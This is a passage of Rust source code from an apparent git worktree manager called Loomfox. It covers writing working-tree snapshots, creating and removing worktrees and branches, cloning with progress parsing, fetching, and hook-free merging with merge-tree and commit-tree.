        let err = tempfile::tempfile().map_err(|error| format!("no scratch file: {error}"))?;
        let mut command = command(Some(dir), args, Hooks::Off)?;
        command.env("GIT_INDEX_FILE", &copy);
        command.stdin(match input {
            Some(file) => std::process::Stdio::from(file),
            None => std::process::Stdio::null(),
        });
        command.stdout(out.try_clone().map_err(|error| error.to_string())?);
        command.stderr(err.try_clone().map_err(|error| error.to_string())?);
        let mut child = command.spawn().map_err(|error| format!("could not run git: {error}"))?;
        let deadline = std::time::Instant::now() + WORK_TREE_TIMEOUT;
        let status = loop {
            match child.try_wait().map_err(|error| format!("could not run git: {error}"))? {
                Some(status) => break status,
                None if std::time::Instant::now() >= deadline => {
                    let _ = child.kill();
                    let _ = child.wait();
                    return Err(format!("git {} took too long", args.first().copied().unwrap_or_default()));
                },
                None => std::thread::sleep(std::time::Duration::from_millis(10)),
            }
        };
        let read_back = |mut file: std::fs::File| {
            use std::io::{Read, Seek};
            let mut text = String::new();
            let _ = file.seek(std::io::SeekFrom::Start(0));
            let mut bytes = Vec::new();
            let _ = file.read_to_end(&mut bytes);
            text.push_str(&String::from_utf8_lossy(&bytes));
            text
        };
        if status.success() {
            Ok(read_back(out))
        } else {
            let stderr = read_back(err).trim().to_string();
            Err(if stderr.is_empty() { format!("git {} failed", args.join(" ")) } else { stderr })
        }
    };
    // A file's bytes, as `git add` would store them: the file itself is git's input (opened
    // here, never following a link). A file's `path` gives git its attributes, so line endings
    // are converted as core.autocrlf and `text`/`eol` say (a CRLF file reviewed on Windows is
    // committed with LF); the repository's filter programs never run here ([`Hooks::Off`]). A
    // link's target is stored as it is.
    let hash = |file: std::fs::File, path: Option<&str>| -> Result<String, String> {
        let as_path = path.map(|path| format!("--path={path}"));
        let args = match &as_path {
            Some(as_path) => vec!["hash-object", "-w", as_path.as_str(), "--stdin"],
            None => vec!["hash-object", "-w", "--no-filters", "--stdin"],
        };
        let sha = call(&args, Some(file))?.trim().to_string();
        if sha.is_empty() { Err("git hash-object gave no id".into()) } else { Ok(sha) }
    };
    let zeros = |sha_len: usize| "0".repeat(sha_len);
    let mut lines: Vec<String> = Vec::new();
    // Submodules: whatever their own HEAD is now (git doesn't look inside them).
    let staged = call(&["ls-files", "-z", "--stage"], None)?;
    let mut gitlinks = std::collections::HashSet::new();
    let mut modes = std::collections::HashMap::new();
    let mut sha_len = 40;
    for entry in staged.split('\0').filter(|entry| !entry.is_empty()) {
        let Some((info, path)) = entry.split_once('\t') else { continue };
        let mut parts = info.split_whitespace();
        let (mode, sha) = (parts.next().unwrap_or_default(), parts.next().unwrap_or_default());
        sha_len = sha.len();
        modes.insert(path.to_string(), mode.to_string());
        if mode == "160000" {
            gitlinks.insert(path.to_string());
            let head = head(&dir.join(path)).ok_or_else(|| format!("Couldn't read the HEAD of submodule {path}."))?;
            lines.push(format!("160000 {head}\t{path}"));
        }
    }
    // As `git add` takes a file's mode: without core.fileMode (Windows sets it false, and there
    // every file reads as runnable) the index's mode, else 100644; with it, the execute bit.
    let file_mode = call(&["config", "--bool", "core.fileMode"], None).map_or(true, |value| value.trim() != "false");
    let listed = call(&["status", "--porcelain=v1", "-z", "--untracked-files=all", "--no-renames", "--ignore-submodules=all"], None)?;
    // A name that isn't UTF-8 wouldn't be found again by the name read here: refuse, never skip.
    if listed.contains('\u{FFFD}') || staged.contains('\u{FFFD}') {
        return Err("A file name here isn't UTF-8, so Loomfox can't tell exactly what changed.".into());
    }
    for entry in listed.split('\0').filter(|entry| entry.len() > 3) {
        let path = &entry[3..];
        if gitlinks.contains(path.trim_end_matches('/')) {
            continue;
        }
        match beneath(dir, path)? {
            Beneath::Missing => lines.push(format!("0 {}\t{path}", zeros(sha_len))),
            Beneath::Dir => {
                // A repository of its own, not yet added: at its HEAD, as `git add` would take it.
                let path = path.trim_end_matches('/');
                let head = head(&dir.join(path)).ok_or_else(|| format!("Couldn't read the HEAD of the repository in {path}."))?;
                lines.push(format!("160000 {head}\t{path}"));
            },
            Beneath::Link(target) => {
                let mut held = tempfile::tempfile().map_err(|error| format!("no scratch file: {error}"))?;
                {
                    use std::io::{Seek, Write};
                    held.write_all(&target).map_err(|error| error.to_string())?;
                    held.seek(std::io::SeekFrom::Start(0)).map_err(|error| error.to_string())?;
                }
                lines.push(format!("120000 {}\t{path}", hash(held, None)?));
            },
            Beneath::File(file, exec) => {
                // As `git add` takes it: the exec bit from disk where git trusts it
                // (`core.fileMode`), else the mode the index records.
                let mode = match modes.get(path).map(String::as_str) {
                    _ if file_mode => if exec { "100755" } else { "100644" },
                    Some("100755") => "100755",
                    _ => "100644",
                };
                lines.push(format!("{mode} {}\t{path}", hash(file, Some(path))?));
            },
        }
    }
    if !lines.is_empty() {
        let mut input = lines.join("\0");
        input.push('\0');
        let mut file = tempfile::tempfile().map_err(|error| format!("no scratch file: {error}"))?;
        {
            use std::io::{Seek, Write};
            file.write_all(input.as_bytes()).map_err(|error| error.to_string())?;
            file.seek(std::io::SeekFrom::Start(0)).map_err(|error| error.to_string())?;
        }
        call(&["update-index", "-z", "--index-info"], Some(file))?;
    }
    let tree = call(&["write-tree"], None)?.trim().to_string();
    if tree.is_empty() {
        return Err("git write-tree gave no tree".into());
    }
    Ok(tree)
}

/// HEAD's short commit id, for a checkout on a detached HEAD (no branch).
pub fn head_short(repo: &Path) -> Option<String> {
    let sha = git(repo, &["rev-parse", "--short", "HEAD"]).ok()?.trim().to_string();
    (!sha.is_empty()).then_some(sha)
}

/// Checks `name` with `git check-ref-format --branch`, returning git's message if it is invalid.
pub fn check_branch_name(repo: &Path, name: &str) -> Result<(), String> {
    if name.trim().is_empty() {
        return Err("Enter a branch name.".into());
    }
    git(repo, &["check-ref-format", "--branch", name])
        .map(|_| ())
        .map_err(|error| error.strip_prefix("fatal: ").map(str::to_string).unwrap_or(error))
}

/// The folder name part for a branch: `/` becomes `-`.
pub fn branch_slug(branch: &str) -> String {
    branch.trim().replace('/', "-")
}

/// `worktrees/{fox}-{slug}` (or `worktrees/{slug}` without a fox) under `project`.
pub fn worktree_dir(project: &Path, fox: Option<&str>, branch: &str) -> PathBuf {
    let slug = branch_slug(branch);
    let name = match fox {
        Some(fox) => format!("{fox}-{}", slug.strip_prefix(&format!("{fox}-")).unwrap_or(&slug)),
        None => slug,
    };
    project.join("worktrees").join(name)
}

/// Creates a branch `branch` from `base` and checks it out in a new worktree under the project's
/// `worktrees/`. Returns the new folder, or git's stderr.
pub fn add_worktree(project: &Path, fox: Option<&str>, branch: &str, base: &str) -> Result<PathBuf, String> {
    let repo = project.join("repo");
    check_branch_name(&repo, branch)?;
    let dir = worktree_dir(project, fox, branch);
    if dir.exists() {
        return Err(format!("{} already exists", dir.display()));
    }
    let dir_arg = dir.to_string_lossy().to_string();
    git_user(&repo, &["worktree", "add", "-b", branch, &dir_arg, base])?;
    Ok(dir)
}

/// Checks out the fox's own branch `{fox}` in `worktrees/{fox}/` of the project: from the
/// repo's current branch when the branch is new, as is when it already exists. Returns the
/// folder, or git's message (for example when a `{fox}/...` branch blocks a `{fox}` branch).
pub fn add_fox_worktree(project: &Path, fox: &str) -> Result<PathBuf, String> {
    let repo = project.join("repo");
    check_branch_name(&repo, fox)?;
    let dir = project.join("worktrees").join(fox);
    if dir.exists() {
        return Err(format!("{} already exists", dir.display()));
    }
    // A folder deleted by hand stays registered until pruned, and blocks `add`.
    git(&repo, &["worktree", "prune"])?;
    let dir_arg = dir.to_string_lossy().to_string();
    let branch_ref = format!("refs/heads/{fox}");
    if git(&repo, &["rev-parse", "--verify", "--quiet", &branch_ref]).is_ok() {
        git_user(&repo, &["worktree", "add", &dir_arg, fox])?;
    } else {
        let base = current_branch(&repo).unwrap_or_else(|| "HEAD".into());
        git_user(&repo, &["worktree", "add", "-b", fox, &dir_arg, &base])?;
    }
    Ok(dir)
}

/// Runs git in `dir`: whether it succeeded, stdout, and stderr (trimmed).
fn git_output(dir: &Path, args: &[&str]) -> Result<(bool, String, String), String> {
    let output =
        command(Some(dir), args, Hooks::Off)?.output().map_err(|error| format!("could not run git: {error}"))?;
    Ok((
        output.status.success(),
        String::from_utf8_lossy(&output.stdout).into_owned(),
        String::from_utf8_lossy(&output.stderr).trim().to_string(),
    ))
}

/// Commits with the user's git identity, or Loomfox's when git has none configured. The
/// repository's hooks run: commits are made when the user asks.
fn commit(dir: &Path, args: &[&str]) -> Result<String, String> {
    match git_user(dir, args) {
        Err(error) if error.contains("tell me who you are") || error.contains("empty ident") => {
            let mut with = vec!["-c", "user.name=Loomfox", "-c", "user.email=loomfox@localhost"];
            with.extend_from_slice(args);
            git_user(dir, &with)
        },
        other => other,
    }
}

/// `git init` in the new folder `dir` on branch `main`, with a README and a first commit.
pub fn init_repo(dir: &Path, name: &str) -> Result<(), String> {
    std::fs::create_dir(dir).map_err(|error| format!("{}: {error}", dir.display()))?;
    git(dir, &["init", "-q", "-b", "main"])?;
    // Made by Loomfox: recorded as trusted.
    trust(dir)?;
    std::fs::write(dir.join("README.md"), format!("# {name}\n")).map_err(|error| error.to_string())?;
    git(dir, &["add", "README.md"])?;
    commit(dir, &["commit", "-q", "-m", &format!("Start {name}")])?;
    Ok(())
}

/// `git clone --progress url dir`, passing each progress line (git's `\r`-separated updates
/// too) to `progress`. Returns git's last lines as the error.
pub fn clone_repo(url: &str, dir: &Path, progress: &mut dyn FnMut(&str)) -> Result<(), String> {
    clone_repo_until(url, dir, progress, &std::sync::atomic::AtomicBool::new(false))
}

/// Said when a clone was stopped by [`clone_repo_until`]'s flag.
pub const CLONE_STOPPED: &str = "Stopped.";

/// [`clone_repo`] that ends git as soon as `stop` is set (checked at each output line, which
/// `--progress` writes several times a second), returning [`CLONE_STOPPED`].
pub fn clone_repo_until(
    url: &str,
    dir: &Path,
    progress: &mut dyn FnMut(&str),
    stop: &std::sync::atomic::AtomicBool,
) -> Result<(), String> {
    use std::io::Read;
    use std::sync::atomic::Ordering;
    if url.trim().is_empty() || url.starts_with('-') {
        return Err("Enter a repository URL.".into());
    }
    let mut child = command(None, &["clone", "--progress", "--", url], Hooks::Off)?
        .arg(dir)
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::piped())
        .spawn()
        .map_err(|error| format!("could not run git: {error}"))?;
    let mut stderr = child.stderr.take().ok_or("could not read git's output")?;
    let mut line = Vec::new();
    let mut tail: Vec<String> = Vec::new();
    let mut byte = [0u8; 1];
    while stderr.read(&mut byte).map_err(|error| error.to_string())? == 1 {
        if byte[0] == b'\r' || byte[0] == b'\n' {
            if stop.load(Ordering::Relaxed) {
                let _ = child.kill();
                let _ = child.wait();
                return Err(CLONE_STOPPED.into());
            }
            let text = String::from_utf8_lossy(&line).trim().to_string();
            if !text.is_empty() {
                progress(&text);
                tail.push(text);
                if tail.len() > 3 {
                    tail.remove(0);
                }
            }
            line.clear();
        } else {
            line.push(byte[0]);
        }
    }
    let status = child.wait().map_err(|error| error.to_string())?;
    if stop.load(Ordering::Relaxed) {
        return Err(CLONE_STOPPED.into());
    }
    if !status.success() {
        return Err(tail.join(" "));
    }
    // Not trusted by itself: a repository from a URL runs its hooks only if the user says so
    // (`NewProject::trust_hooks`).
    Ok(())
}

/// How far a clone is, from one of git's `--progress` lines.
#[derive(Clone, Copy, Debug, PartialEq)]
pub enum CloneStep {
    /// The remote answered ("remote: Enumerating objects…", "Cloning into…").
    Found,
    /// "Receiving objects:  62% (…), 48.00 MiB | …": the percent and the megabytes so far.
    Copying { percent: u8, mb: Option<f64> },
    /// "Resolving deltas" or "Updating files": everything is here.
    Unpacking,
}

/// Reads a `git clone --progress` line; None for lines that say nothing about progress.
pub fn clone_step(line: &str) -> Option<CloneStep> {
    let line = line.trim();
    if let Some(rest) = line.strip_prefix("Receiving objects:") {
        let percent = rest.trim_start().split('%').next()?.trim().parse::<u8>().ok()?.min(100);
        // ", 48.00 MiB | 5.00 MiB/s" (KiB early on, GiB for large repositories).
        let mb = rest.split(", ").nth(1).and_then(|size| {
            let size = size.split('|').next()?.trim();
            let (number, unit) = size.split_once(' ')?;
            let number: f64 = number.parse().ok()?;
            match unit.trim() {
                "KiB" => Some(number / 1024.0),
                "MiB" => Some(number),
                "GiB" => Some(number * 1024.0),
                "bytes" => Some(number / (1024.0 * 1024.0)),
                _ => None,
            }
        });
        return Some(CloneStep::Copying { percent, mb });
    }
    if line.starts_with("Resolving deltas:") || line.starts_with("Updating files:") || line.starts_with("Checking out files:") {
        return Some(CloneStep::Unpacking);
    }
    if line.starts_with("remote:") || line.starts_with("Cloning into") {
        return Some(CloneStep::Found);
    }
    None
}

/// The branch `HEAD` names in `git ls-remote --symref` output ("ref: refs/heads/main\tHEAD").
pub fn symref_head(text: &str) -> Option<String> {
    text.lines().find_map(|line| {
        let rest = line.strip_prefix("ref: refs/heads/")?;
        let (branch, target) = rest.split_once('\t')?;
        (target.trim() == "HEAD" && !branch.is_empty()).then(|| branch.to_string())
    })
}

/// The default branch of the repository at `url` (`git ls-remote --symref url HEAD`, no
/// prompts, no hooks): Ok(None) when it answers without naming one, Err when it can't be read.
pub fn remote_head(url: &str) -> Result<Option<String>, String> {
    if url.trim().is_empty() || url.starts_with('-') {
        return Err("Enter a repository URL.".into());
    }
    let output = command(None, &["ls-remote", "--symref", "--", url, "HEAD"], Hooks::Off)?
        .stdin(std::process::Stdio::null())
        .output()
        .map_err(|error| format!("could not run git: {error}"))?;
    if !output.status.success() {
        let said = String::from_utf8_lossy(&output.stderr);
        return Err(said.lines().rfind(|line| !line.trim().is_empty()).unwrap_or("git could not read it").trim().to_string());
    }
    Ok(symref_head(&String::from_utf8_lossy(&output.stdout)))
}

/// The top folder of the git repository containing `dir`, if any.
/// Read from the files, without running git.
pub fn top_level(dir: &Path) -> Option<PathBuf> {
    // A folder that's gone isn't in the repository of whatever holds it.
    if !dir.exists() {
        return None;
    }
    locate(dir).map(|(top, _)| top)
}

/// The repository's local branches, the most recently committed to first.
pub fn local_branches(repo: &Path) -> Vec<String> {
    git(repo, &["for-each-ref", "--sort=-committerdate", "--format=%(refname:short)", "refs/heads"])
        .map(|text| text.lines().map(str::trim).filter(|line| !line.is_empty()).map(str::to_string).collect())
        .unwrap_or_default()
}

/// The branches of `origin` git knows of (`origin/main`, …), newest first; not `origin/HEAD`.
pub fn remote_branches(repo: &Path) -> Vec<String> {
    git(repo, &["for-each-ref", "--sort=-committerdate", "--format=%(refname:short)", "refs/remotes/origin"])
        .map(|text| {
            text.lines()
                .map(str::trim)
                .filter(|line| line.starts_with("origin/") && *line != "origin/HEAD")
                .map(str::to_string)
                .collect()
        })
        .unwrap_or_default()
}

/// What a new worktree starts from by default: the branch `origin/HEAD` points at, else the first
/// of origin/main, origin/master, main and master that exists (after Orca's default base ref),
/// else the branch checked out.
pub fn default_base(repo: &Path) -> Option<String> {
    let probes = ["refs/remotes/origin/HEAD", "refs/remotes/origin/main", "refs/remotes/origin/master", "refs/heads/main", "refs/heads/master"];
    // A character class matches the exact name only (not origin/main/topic).
    let patterns: Vec<String> = probes.iter().map(|probe| format!("{}[{}]", &probe[..probe.len() - 1], &probe[probe.len() - 1..])).collect();
    let mut args = vec!["for-each-ref", "--format=%(refname)%00%(symref)"];
    args.extend(patterns.iter().map(String::as_str));
    let found = git(repo, &args).unwrap_or_default();
    let mut present = Vec::new();
    for line in found.lines() {
        let Some((name, target)) = line.split_once('\0') else { continue };
        if name == probes[0] {
            if let Some(branch) = target.strip_prefix("refs/remotes/").filter(|branch| !branch.is_empty()) {
                return Some(branch.to_string());
            }
            continue;
        }
        present.push(name.to_string());
    }
    probes[1..]
        .iter()
        .find(|probe| present.iter().any(|name| name == *probe))
        .map(|probe| probe.trim_start_matches("refs/remotes/").trim_start_matches("refs/heads/").to_string())
        .or_else(|| current_branch(repo))
}

/// Brings `origin/<branch>` up to date (`git fetch origin <branch>`), giving up after `timeout`.
pub fn fetch_branch(repo: &Path, branch: &str, timeout: std::time::Duration) -> Result<(), String> {
    use std::process::Stdio;
    // The name comes from a task's base: a plain branch only, then the refspec is ours alone.
    check_plain_branch(repo, branch)?;
    let refspec = format!("+refs/heads/{branch}:refs/remotes/origin/{branch}");
    // Not trusted: the user's helpers only for a github.com URL literal, else none by name.
    let destination = (!trusted(repo)).then(|| github_destination(repo)).flatten();
    refuse_alternates(repo)?;
    // Origin's own git-upload-pack, never a program the repository's config names.
    let mut command = match &destination {
        Some(url) => command_with(
            Some(repo),
            &["fetch", "--quiet", "--no-tags", "--upload-pack=git-upload-pack", "--end-of-options", url, &refspec],
            Hooks::Off,
            Some(Credentials::User(user_remote(url))),
        )?,
        None => command(
            Some(repo),
            &["fetch", "--quiet", "--no-tags", "--upload-pack=git-upload-pack", "--end-of-options", "origin", &refspec],
            Hooks::Off,
        )?,
    };
    command.stdin(Stdio::null()).stdout(Stdio::null()).stderr(Stdio::piped());
    crate::platform::own_group(&mut command);
    let mut child = command.spawn().map_err(|error| format!("could not run git: {error}"))?;
    let start = std::time::Instant::now();
    loop {
        match child.try_wait() {
            Ok(Some(status)) if status.success() => return Ok(()),
            Ok(Some(_)) => {
                let mut why = String::new();
                if let Some(err) = child.stderr.as_mut() {
                    use std::io::Read;
                    let _ = err.take(4_096).read_to_string(&mut why);
                }
                return Err(why.lines().map(str::trim).find(|line| !line.is_empty()).unwrap_or("git fetch failed").to_string());
            },
            Ok(None) if start.elapsed() > timeout => {
                crate::platform::kill_group(child.id());
                let _ = child.wait();
                return Err(format!("origin didn't answer within {}s", timeout.as_secs()));
            },
            Ok(None) => std::thread::sleep(std::time::Duration::from_millis(40)),
            Err(error) => return Err(error.to_string()),
        }
    }
}

/// Whether `name` (a branch, `origin/…` or any revision) names a commit in `repo`.
pub fn has_ref(repo: &Path, name: &str) -> bool {
    git(repo, &["rev-parse", "--verify", "--quiet", &format!("{name}^{{commit}}")]).is_ok()
}

/// Checks out only `folders` (and the files at the top) in the worktree at `dir`: git's
/// cone-mode sparse checkout.
pub fn set_sparse(dir: &Path, folders: &[String]) -> Result<(), String> {
    let mut args = vec!["sparse-checkout", "set", "--cone", "--"];
    args.extend(folders.iter().map(String::as_str));
    git(dir, &args).map(|_| ())
}

/// Whether `branch` exists in `repo`.
pub fn has_branch(repo: &Path, branch: &str) -> bool {
    git(repo, &["rev-parse", "--verify", "--quiet", &format!("refs/heads/{branch}")]).is_ok()
}

/// Checks out `branch` in the new folder `dir`: created from `base` when it doesn't exist yet.
pub fn add_branch_worktree(repo: &Path, dir: &Path, branch: &str, base: &str) -> Result<(), String> {
    check_branch_name(repo, branch)?;
    if dir.exists() {
        return Err(format!("{} already exists", dir.display()));
    }
    git(repo, &["worktree", "prune"])?;
    let dir_arg = dir.to_string_lossy().to_string();
    if has_branch(repo, branch) {
        git_user(repo, &["worktree", "add", &dir_arg, branch])?;
    } else {
        git_user(repo, &["worktree", "add", "-b", branch, &dir_arg, base])?;
    }
    Ok(())
}

/// Files with uncommitted changes in `dir` (untracked ones too), as git prints them.
pub fn dirty_files(dir: &Path) -> Result<Vec<String>, String> {
    let text = git(dir, &["status", "--porcelain=v1", "--untracked-files=all"])?;
    Ok(text.lines().filter(|line| line.len() > 3).map(|line| line[3..].to_string()).collect())
}

/// Each changed file in `dir` (relative to the repository's top) with its status letter, as
/// editors show it: `M` modified, `A` added, `D` deleted, `R` renamed, `C` copied, `U`
/// untracked.
pub fn file_statuses(dir: &Path) -> Result<Vec<(char, String)>, String> {
    let text = git(dir, &["status", "--porcelain=v1", "--untracked-files=all"])?;
    Ok(parse_file_statuses(&text))
}

fn parse_file_statuses(text: &str) -> Vec<(char, String)> {
    text.lines()
        .filter(|line| line.len() > 3)
        .filter_map(|line| {
            let (code, path) = line.split_at(2);
            let path = path[1..].rsplit(" -> ").next().unwrap_or_default().trim_matches('"').to_string();
            let letter = if code == "??" {
                'U'
            } else {
                // The working tree's state first, then the index's.
                let pick = |c: char| matches!(c, 'M' | 'A' | 'D' | 'R' | 'C').then_some(c);
                let mut chars = code.chars();
                let (index, tree) = (chars.next()?, chars.next()?);
                pick(tree).or(pick(index))?
            };
            Some((letter, path))
        })
        .collect()
}

/// Changed files with their letters, and ignored paths.
pub type Statuses = (Vec<(char, String)>, Vec<String>);

/// The repository at `top`'s changed files (as [`file_statuses`]) and its ignored paths
/// (ignored folders whole, ending in `/`), relative to `top`. Read NUL-separated, so names
/// with quotes, newlines or non-ASCII letters come through exactly.
pub fn statuses_with_ignored(top: &Path) -> Result<Statuses, String> {
    let text = git(top, &["status", "--porcelain=v1", "-z", "--untracked-files=all", "--ignored=matching"])?;
    Ok(parse_statuses_z(&text))
}

fn parse_statuses_z(text: &str) -> Statuses {
    let (mut changes, mut ignored) = (Vec::new(), Vec::new());
    let mut fields = text.split('\0').filter(|field| !field.is_empty());
    while let Some(field) = fields.next() {
        if field.len() < 4 {
            continue;
        }
        let (code, path) = (&field[..2], field[3..].to_string());
        // A rename or copy is followed by its old path.
        if code.contains(['R', 'C']) {
            fields.next();
        }
        match code {
            "!!" => ignored.push(path),
            "??" => changes.push(('U', path)),
            _ => {
                let pick = |c: char| matches!(c, 'M' | 'A' | 'D' | 'R' | 'C').then_some(c);
                let mut chars = code.chars();
                let (index, tree) = (chars.next().unwrap_or(' '), chars.next().unwrap_or(' '));
                if let Some(letter) = pick(tree).or(pick(index)) {
                    changes.push((letter, path));
                }
            },
        }
    }
    (changes, ignored)
}

/// Commits every change in `dir`, untracked files included.
pub fn commit_all(dir: &Path, message: &str) -> Result<(), String> {
    git_user(dir, &["add", "-A"])?;
    commit(dir, &["commit", "-q", "-m", message]).map(|_| ())
}

/// Commits on `branch` not on `base`.
pub fn ahead_of(repo: &Path, base: &str, branch: &str) -> Option<usize> {
    git(repo, &["rev-list", "--count", &format!("{base}..{branch}")]).ok()?.trim().parse().ok()
}

/// One-line summaries of the commits `merge_branch` would bring in.
pub fn commits_between(repo: &Path, base: &str, branch: &str) -> Result<Vec<String>, String> {
    let text = git(repo, &["log", "--format=%h %s", &format!("{base}..{branch}")])?;
    Ok(text.lines().map(str::to_string).collect())
}

/// Why a merge didn't happen.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum MergeError {
    /// These files changed on both sides.
    Conflicts(Vec<String>),
    /// A branch isn't at the commit it was to merge at: why.
    Moved(String),
    Git(String),
}

/// Merges `branch` into `base` without touching any working tree until the result is known:
/// the merge is computed with `git merge-tree`, committed with `commit-tree` (always a merge
/// commit, like `--no-ff`), and `base` moves to it, by a fast-forward in the folder where it is
/// checked out (which fails cleanly if local changes there would be overwritten) or by
/// `update-ref`. Returns the new commit.
pub fn merge_branch(repo: &Path, base: &str, branch: &str, message: &str) -> Result<String, MergeError> {
    merge_branch_at(repo, base, branch, None, message)
}

/// [`merge_branch`], of `branch` only while it is at commit `expected`: what was reviewed is
/// what merges (that very commit), and a branch that moved since is refused.
pub fn merge_branch_at(repo: &Path, base: &str, branch: &str, expected: Option<&str>, message: &str) -> Result<String, MergeError> {
    let rev = |name: &str| {
        git(repo, &["rev-parse", "--verify", &format!("refs/heads/{name}")])
            .map(|sha| sha.trim().to_string())
            .map_err(MergeError::Git)
    };
    let (base_sha, branch_sha) = (rev(base)?, rev(branch)?);
    if let Some(expected) = expected.filter(|expected| *expected != branch_sha) {
        return Err(MergeError::Moved(format!("{branch} moved to {branch_sha} after {expected} was reviewed; nothing was merged.")));
    }
    merge_commit_into(repo, base, &base_sha, &branch_sha, message)
}

/// [`merge_branch`] of exact commits: `branch_sha` into `base`, which must still be at
/// `base_sha` (full ids). The merge commit's parents are those two; `base` only moves from
/// `base_sha` to it (checked again right before), else nothing moves.
pub fn merge_commit_into(repo: &Path, base: &str, base_sha: &str, branch_sha: &str, message: &str) -> Result<String, MergeError> {
    let base_ref = format!("refs/heads/{base}");
    let moved = || MergeError::Moved(format!("{base} moved while merging, so nothing was merged."));
    if commit_of(repo, &base_ref).as_deref() != Some(base_sha) {
        return Err(moved());
    }
    let tree = match merge_tree(repo, base_sha, branch_sha).map_err(MergeError::Git)? {
        Ok(tree) => tree,
        Err(files) => return Err(MergeError::Conflicts(files)),
    };
    commit_tree_into(repo, base, base_sha, branch_sha, &tree, message)
}

/// A commit of `tree` on `parent`, written to the object store only (no ref moves): how
/// uncommitted work would commit, so its merge can be worked out before it is made.
pub fn commit_of_tree(repo: &Path, tree: &str, parent: &str) -> Result<String, String> {
    Ok(commit(repo, &["commit-tree", tree, "-p", parent, "-m", "Uncommitted work"])?.trim().to_string())
}

/// The merge commit of `base_sha` and `branch_sha` with exactly `tree` (already checked: the
/// merge is never redone here), moved onto `base` as [`merge_commit_into`] does: only from
/// `base_sha`, else nothing moves. Refuses, before moving anything, when the commit made
/// doesn't hold `tree`.
pub fn commit_tree_into(repo: &Path, base: &str, base_sha: &str, branch_sha: &str, tree: &str, message: &str) -> Result<String, MergeError> {
    let base_ref = format!("refs/heads/{base}");
    let moved = || MergeError::Moved(format!("{base} moved while merging, so nothing was merged."));
    if commit_of(repo, &base_ref).as_deref() != Some(base_sha) {
        return Err(moved());
    }
    let (base_sha, branch_sha) = (base_sha.to_string(), branch_sha.to_string());
    let commit_sha = commit(repo, &["commit-tree", tree, "-p", &base_sha, "-p", &branch_sha, "-m", message])
        .map_err(MergeError::Git)?
        .trim()
        .to_string();
    if tree_of(repo, &commit_sha).ok().as_deref() != Some(tree) {
        return Err(MergeError::Git(format!("The merge commit doesn't hold the merge that was checked, so {base} didn't move.")));
    }
    let checkout = list_worktrees(repo)
        .map_err(MergeError::Git)?
        .into_iter()
        .find(|tree| tree.branch.as_deref() == Some(base) && tree.path.is_dir());
    match checkout {
        Some(tree) if commit_of(&tree.path, "HEAD").as_deref() != Some(base_sha.as_str()) => return Err(moved()),
        Some(tree) => git_user(&tree.path, &["merge", "-q", "--ff-only", &commit_sha]).map_err(|error| {
            MergeError::Git(format!(
                "{base} has local changes in {} that the merge would overwrite: {error}",
                tree.path.display()
            ))
        })?,
        None => git(repo, &["update-ref", &format!("refs/heads/{base}"), &commit_sha, &base_sha])
            .map_err(MergeError::Git)?,
    };
    Ok(commit_sha)
}

/// The full commit id `name` (a full ref such as `refs/heads/main`, or `HEAD`) points at.
pub fn commit_of(repo: &Path, name: &str) -> Option<String> {
    git(repo, &["rev-parse", "--verify", "--quiet", &format!("{name}^{{commit}}")])
        .ok()
        .map(|sha| sha.trim().to_string())
        .filter(|sha| !sha.is_empty())
}

/// The full ids of `commit`'s parents, in order.
pub fn parents_of(repo: &Path, commit: &str) -> Option<Vec<String>> {
    let line = git(repo, &["rev-list", "--parents", "-n", "1", commit]).ok()?;
    let mut ids = line.split_whitespace().map(str::to_string);
    ids.next()?;
    Some(ids.collect())
}

/// Whether `commit` is exactly a clean merge of its two parents: two parents, and the tree
/// `git merge-tree` makes of them. Nothing else slipped into it.
pub fn is_plain_merge(repo: &Path, commit: &str) -> bool {
    let Some(parents) = parents_of(repo, commit).filter(|parents| parents.len() == 2) else { return false };
    let made = git_output(repo, &["merge-tree", "--write-tree", &parents[0], &parents[1]])
        .ok()
        .filter(|(ok, _, _)| *ok)
        .and_then(|(_, out, _)| out.lines().next().map(|tree| tree.trim().to_string()));
    let tree = git(repo, &["rev-parse", "--verify", "--quiet", &format!("{commit}^{{tree}}")]).ok().map(|tree| tree.trim().to_string());
    made.is_some() && made == tree
}

/// Removes the worktree folder `dir` (`force`: even with changes) and prunes git's record of it.
pub fn remove_worktree(repo: &Path, dir: &Path, force: bool) -> Result<(), String> {
    let dir_arg = dir.to_string_lossy().to_string();
    let mut args = vec!["worktree", "remove"];
    if force {
        args.push("--force");
    }
    args.push(&dir_arg);
    git(repo, &args)?;
    git(repo, &["worktree", "prune"]).map(|_| ())
}

/// Whether `commit` is already in `base` (`git merge-base --is-ancestor`); None when git
/// couldn't tell.
pub fn is_ancestor(repo: &Path, commit: &str, base: &str) -> Option<bool> {
    let (ok, _, stderr) = git_output(repo, &["merge-base", "--is-ancestor", commit, base]).ok()?;
    if ok {
        Some(true)
    } else if stderr.trim().is_empty() {
        Some(false)
    } else {
        None
    }
}

/// When the commit checked out in `dir` was made (seconds since the epoch).
pub fn head_time(dir: &Path) -> Option<u64> {
    git(dir, &["log", "-1", "--format=%ct"]).ok()?.trim().parse().ok()
}

/// Whether the linked worktree at `dir` is locked (`git worktree lock`): Loomfox treats that as
/// pinned.
pub fn worktree_locked(dir: &Path) -> bool {
    gitdir_file(&dir.join(".git")).is_some_and(|gitdir| gitdir.join("locked").exists())
}

/// Deletes `branch`, merged or not.
pub fn delete_branch(repo: &Path, branch: &str) -> Result<(), String> {
    git(repo, &["branch", "-q", "-D", branch]).map(|_| ())
}

/// Deletes the local branch `branch` only if git sees it merged (`git branch -d`).
pub fn delete_merged_branch(repo: &Path, branch: &str) -> Result<(), String> {
    git(repo, &["branch", "-q", "-d", branch]).map(|_| ())
}

/// Renames local branch `from` to `to` (`git branch -m`, refused when `to` exists). A worktree
/// that has `from` checked out follows it to `to`.
pub fn rename_branch(repo: &Path, from: &str, to: &str) -> Result<(), String> {
    check_plain_branch(repo, from)?;
    check_plain_branch(repo, to)?;
    git(repo, &["branch", "-m", "--", from, to]).map(|_| ())
}

/// Moves the linked worktree at `from` to `to` (`git worktree move`): git keeps it linked, with
/// its index, uncommitted and untracked files.
pub fn move_worktree(repo: &Path, from: &Path, to: &Path) -> Result<(), String> {
    let (from, to) = (from.to_string_lossy().to_string(), to.to_string_lossy().to_string());
    git(repo, &["worktree", "move", &from, &to]).map(|_| ())
}


/// One file's changes.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct FileDiff {
    pub path: String,
    /// Unified diff text, starting at its `diff --git` line.
    pub text: String,
    /// From a tree walk ([`diff_trees`]): each side's mode as the tree holds it (`100644`,
